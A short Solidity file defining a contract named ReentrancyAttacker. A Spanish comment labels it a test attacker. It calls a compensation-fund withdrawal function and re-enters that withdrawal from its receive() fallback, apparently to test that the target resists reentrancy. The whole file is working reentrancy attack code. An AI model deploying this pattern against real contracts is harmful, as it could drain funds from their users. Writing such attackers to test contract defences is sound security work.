// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IFondoCompensacion {
    function retirarFondoCompensacion() external;
}

/// @notice Atacante de prueba. Durante la recepción intenta retirar otra vez.
contract ReentrancyAttacker {
    function atacarFondo(address plataforma) external {
        IFondoCompensacion(plataforma).retirarFondoCompensacion();
    }

    receive() external payable {
        try IFondoCompensacion(msg.sender).retirarFondoCompensacion() {} catch {}
    }
}
